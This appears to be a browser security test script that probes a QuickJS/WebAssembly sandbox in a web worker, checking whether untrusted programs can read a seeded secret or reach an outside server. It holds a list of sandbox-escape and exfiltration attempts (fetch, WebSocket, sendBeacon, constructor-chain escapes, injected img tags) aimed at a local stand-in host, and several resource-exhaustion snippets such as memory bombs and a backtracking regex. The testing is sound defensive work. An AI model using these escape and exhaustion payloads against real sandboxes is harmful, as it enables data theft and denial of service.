// The design that shipped: the program runs inside a JavaScript interpreter compiled to WebAssembly (QuickJS), in a
// worker of the app. No frame. This bundles the app's OWN worker (src/lib/explainer/worker.ts) and drives it on a
// page under the app's own Content-Security-Policy, enforced (nginx.conf's line).
// NO_CSP=1 serves the page without it: what a program cannot do then, the interpreter alone stops.
// The page holds a secret in a cookie, web storage, IndexedDB, OPFS and behind /api/me; an outside server counts what
// reaches it. A program that gets either is a leak, and the script exits 1.
// Usage: node interpreter-probe.mjs <chromium|firefox|webkit> …   (see README.md)
import http from "node:http";
import { readFileSync } from "node:fs";
import { BROWSERS } from "./browsers.mjs";
import { build } from "esbuild";

const sleep = (ms) => new Promise((done) => setTimeout(done, ms));
const nginx = readFileSync(new URL("../../../../docker/nginx/nginx.conf", import.meta.url), "utf8");
const APP_CSP = /default "(default-src [^"]+)";/.exec(nginx)[1];

const bundle = (await build({ entryPoints: [new URL("../../src/lib/explainer/worker.ts", import.meta.url).pathname], bundle: true, write: false, format: "esm", minify: true, logLevel: "warning" })).outputFiles[0].text;

const PAGE = `
let last = performance.now(); window.maxGap = 0;
setInterval(() => { const now = performance.now(); window.maxGap = Math.max(window.maxGap, now - last); last = now; }, 50);
// One run in a fresh worker; the page ends the worker after 3 s whatever the interpreter does.
window.run = (code) => {
  window.answer = null; window.maxGap = 0;
  const worker = new Worker("/worker.js", { type: "module" });
  const timer = setTimeout(() => { worker.terminate(); window.answer = { outcome: "worker terminated by the page" }; }, 3000);
  worker.onerror = (e) => { clearTimeout(timer); window.answer = { outcome: "worker error " + e.message }; };
  worker.onmessage = ({ data }) => {
    if ("ready" in data) return worker.postMessage({ source: code, inputs: {} });
    clearTimeout(timer); worker.terminate();
    const { result } = data;
    window.answer = { outcome: result.ok ? "drew " + result.frame.items.map((i) => i.text).join(" ").slice(0, 120) : "stopped: " + result.reason, frame: JSON.stringify(result.frame), said: result.ok ? result.frame.items.map((i) => i.text).filter(Boolean) : [] };
  };
  return true;
};`;

const SECRET = "onden-secret-7f3a";
const hits = [];
const outside = http.createServer((request, response) => { hits.push(request.url); response.writeHead(200, { "access-control-allow-origin": "*" }); response.end("x"); });
outside.on("upgrade", (request, socket) => { hits.push(`upgrade ${request.url}`); socket.destroy(); });
await new Promise((done) => outside.listen(0, "127.0.0.1", done));
const OUTSIDE = `http://localhost:${outside.address().port}`;

// The same worker, a real request from the page itself: proof that the outside server is reachable and counts.
const CONTROL = `fetch(${JSON.stringify(OUTSIDE + "/control")}, { mode: "no-cors" }).catch(() => {}); true`;
const SEED = `(window.seeded = false, (async () => {
  document.cookie = "k=${SECRET}"; localStorage.k = "${SECRET}"; sessionStorage.k = "${SECRET}";
  await new Promise((done) => { const open = indexedDB.open("secrets"); open.onupgradeneeded = () => open.result.createObjectStore("s").put("${SECRET}", "k"); open.onsuccess = done; });
  try { const file = await (await navigator.storage.getDirectory()).getFileHandle("k", { create: true }); const out = await file.createWritable(); await out.write("${SECRET}"); await out.close(); } catch {}
})().then(() => { window.seeded = true; }), true)`;

// Every way out a program could think of. Each line says what it got; none may hold the secret or reach the outside.
const at = JSON.stringify(OUTSIDE);
const ATTEMPTS = [
  "typeof document", "document.cookie", "localStorage.k", "sessionStorage.k", "typeof indexedDB", "typeof navigator",
  "navigator.storage.getDirectory()", "typeof caches", `fetch("/api/me")`, `fetch(${at} + "/fetch")`, `new XMLHttpRequest()`,
  `new WebSocket(${at}.replace("http", "ws") + "/ws")`, `new EventSource(${at} + "/sse")`, `new Image().src = ${at} + "/img"`,
  `importScripts(${at} + "/scripts.js")`, `new Worker(${at} + "/worker.js")`, `new BroadcastChannel("x")`,
  `navigator.sendBeacon(${at} + "/beacon")`, `this.constructor.constructor("return this")().fetch(${at} + "/escape")`,
  `(async () => {}).constructor("return fetch")`, `Object.getOwnPropertyNames(globalThis).join(" ")`,
];
const PROBE = `${JSON.stringify(ATTEMPTS)}.forEach((code) => { let got; try { got = String((0, eval)(code)); } catch (e) { got = "refused: " + e.name; } say(code + " -> " + got); });
import(${at} + "/import.js").then((m) => say("imported"));
rect(0, 0, 1, 1, { fill: "url(" + ${at} + "/fill.png)", stroke: ${at} });
label(0, 0, "<img src=" + ${at} + "/label.png>"); say("<img src=" + ${at} + "/say.png>"); table([[${at} + "/cell.png"]]);`;

const app = http.createServer((request, response) => {
  if (request.url === "/api/me") { response.end(request.headers.cookie?.includes(SECRET) ? SECRET : "who"); return; }
  const files = { "/worker.js": ["text/javascript", bundle], "/page.js": ["text/javascript", PAGE], "/": ["text/html", `<!doctype html><meta charset="utf-8"><title>app</title><script src="/page.js"></script>`] };
  const [type, body] = files[new URL(request.url, "http://x").pathname] ?? ["text/plain", ""];
  response.writeHead(200, { "content-type": type, ...(type === "text/html" && !process.env.NO_CSP ? { "content-security-policy": APP_CSP } : {}) });
  response.end(body);
});
await new Promise((done) => app.listen(0, "127.0.0.1", done));

const NAMES = ["document", "window", "self", "fetch", "XMLHttpRequest", "WebSocket", "RTCPeerConnection", "indexedDB", "localStorage", "navigator", "postMessage", "importScripts", "require", "process", "setTimeout", "WebAssembly"];
const CASES = {
  "names that exist": `say(JSON.stringify(${JSON.stringify(NAMES)}.filter((n) => typeof globalThis[n] !== "undefined")))`,
  "dynamic import": `import("/api/me"); say("asked")`,
  "endless loop": `while (true) {}`,
  "loop inside eval": `eval("for(;;){}")`,
  "deep recursion": `const f = () => f(); f()`,
  "array bomb": `const a = []; while (true) a.push(new Array(10000).fill(1))`,
  "typed array bomb": `const a = []; while (true) a.push(new Uint8Array(1e6))`,
  "string bomb": `let s = "xxxxxxxx"; while (true) s += s`,
  "one huge allocation": `"x".repeat(2 ** 30).length`,
  "backtracking regex": `/(a+)+$/.test("a".repeat(40) + "b")`,
  "one long native call": `const a = new Array(3e6).fill(0); for (;;) a.indexOf(1)`,
  "lots of output": `for (;;) { say("x".repeat(2000)); rect(0, 0, 1, 1) }`,
  "output to the limit": `for (let i = 0; i < 199; i++) say("x".repeat(1900))`,
  "normal program": `let s = 0; for (let i = 0; i < 1e5; i++) s += i; say(s)`,
};
let leaked = false;

for (const name of process.argv.slice(2)) {
  const browser = await BROWSERS[name]();
  const out = { version: browser.version };
  try {
    await browser.goto(`http://127.0.0.1:${app.address().port}/`);
    await browser.run(SEED);
    for (let i = 0; i < 50 && !(await browser.run("window.seeded")); i += 1) await sleep(100);
    hits.length = 0;
    await browser.run(`window.run(${JSON.stringify(PROBE)})`);
    let probe = null;
    for (let i = 0; i < 80 && !probe; i += 1) { await sleep(100); probe = await browser.run("window.answer"); }
    await sleep(1000);
    const reached = [...hits];
    await browser.run(CONTROL);
    await sleep(500);
    out.attempts = probe.said;
    out["reached the outside"] = reached;
    out["holds the secret"] = String(probe.frame).includes(SECRET);
    out["control request arrived"] = hits.includes("/control");
    // With the CSP on, the page's own control request is refused too: the proof that the server counts is the NO_CSP run.
    if (!probe.said?.length || reached.length || out["holds the secret"] || (process.env.NO_CSP && !out["control request arrived"])) leaked = true;
    for (const [label, code] of Object.entries(CASES)) {
      await browser.run(`window.run(${JSON.stringify(code)})`);
      let answer = null;
      for (let i = 0; i < 80 && !answer; i += 1) { await sleep(100); answer = await browser.run("window.answer"); }
      out[label] = `${answer?.outcome} | page stopped ${Math.round(await browser.run("window.maxGap"))} ms`;
    }
  } catch (error) {
    out.error = error.message;
    leaked = true;
  } finally {
    await browser.close();
  }
  console.log(JSON.stringify({ [name]: out }, null, 1));
}
app.close();
outside.close();
process.exit(leaked ? 1 : 0);
